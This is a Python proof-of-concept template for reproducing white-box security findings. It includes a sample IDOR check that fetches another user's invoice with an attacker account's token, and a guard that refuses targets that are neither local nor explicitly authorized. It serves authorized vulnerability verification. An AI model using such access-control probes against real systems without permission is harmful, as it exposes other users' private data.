#!/usr/bin/env python3
"""
Proof-of-concept template for a white-box finding. Copy it per finding (poc_<id>.py), fill in
FINDING and exploit(), and run it ONLY against a local or explicitly authorized test instance.

The script refuses non-local targets unless the host is listed in --authorized-hosts, prints the
evidence it collected, and exits:
  0 = vulnerability reproduced, 1 = not reproduced (fixed or hypothesis wrong), 2 = setup error

Keep PoCs minimal: prove the impact with a benign marker (read a canary record, write a marker
file in /tmp, trigger a request to a local listener). No destructive payloads, no persistence.

Usage:
  python3 poc_<id>.py --target http://127.0.0.1:8000
  python3 poc_<id>.py --target https://staging.app.example --authorized-hosts staging.app.example
"""

import argparse
import ipaddress
import json
import socket
import sys
import urllib.error
import urllib.request
from urllib.parse import urlparse

FINDING = {
    "id": "WB-001",
    "title": "IDOR: any user can read any invoice",
    "cwe": "CWE-639",
    "location": "app/views.py:42 get_invoice()",
    "precondition": "two test accounts: attacker (user A) and victim (user B) with invoice 1002",
}


# Loopback, RFC 1918 (Docker and lab networks) and IPv6 ULA. Not ipaddress.is_private, which also
# covers documentation and other special-purpose ranges.
LOCAL_NETS = [ipaddress.ip_network(n) for n in ("127.0.0.0/8", "10.0.0.0/8", "172.16.0.0/12",
                                                "192.168.0.0/16", "::1/128", "fc00::/7")]


def is_local(host):
    try:
        addrs = {info[4][0].split("%")[0] for info in socket.getaddrinfo(host, None)}
    except socket.gaierror:
        return False
    return bool(addrs) and all(any(ipaddress.ip_address(a) in net for net in LOCAL_NETS) for a in addrs)


def request(method, url, token=None, body=None):
    data = json.dumps(body).encode() if body is not None else None
    headers = {"Content-Type": "application/json"}
    if token:
        headers["Authorization"] = f"Bearer {token}"
    req = urllib.request.Request(url, data=data, headers=headers, method=method)
    try:
        with urllib.request.urlopen(req, timeout=15) as resp:  # noqa: S310 - target checked by main()
            return resp.status, resp.read().decode("utf-8", errors="replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", errors="replace")


def exploit(target, args):
    """Return (reproduced: bool, evidence: dict). Replace with the finding's minimal steps."""
    status, body = request("GET", f"{target}/api/invoices/1002", token=args.attacker_token)
    reproduced = status == 200 and "victim-canary" in body
    return reproduced, {"request": "GET /api/invoices/1002 as user A", "status": status, "body": body[:300]}


def main() -> int:
    ap = argparse.ArgumentParser(description=f"PoC for {FINDING['id']}: {FINDING['title']}")
    ap.add_argument("--target", required=True, help="Base URL of the test instance")
    ap.add_argument("--authorized-hosts", default="", help="Comma-separated non-local hosts you are authorized to test")
    ap.add_argument("--attacker-token", default="", help="Session/API token of the attacker test account")
    args = ap.parse_args()

    host = urlparse(args.target).hostname or ""
    allowed = {h.strip() for h in args.authorized_hosts.split(",") if h.strip()}
    if not is_local(host) and host not in allowed:
        print(f"Refusing to run against {host}: not local and not in --authorized-hosts", file=sys.stderr)
        return 2
    try:
        reproduced, evidence = exploit(args.target.rstrip("/"), args)
    except (urllib.error.URLError, OSError) as e:
        print(f"Setup error: {e}", file=sys.stderr)
        return 2
    print(json.dumps({"finding": FINDING, "reproduced": reproduced, "evidence": evidence}, indent=2))
    return 0 if reproduced else 1


if __name__ == "__main__":
    sys.exit(main())
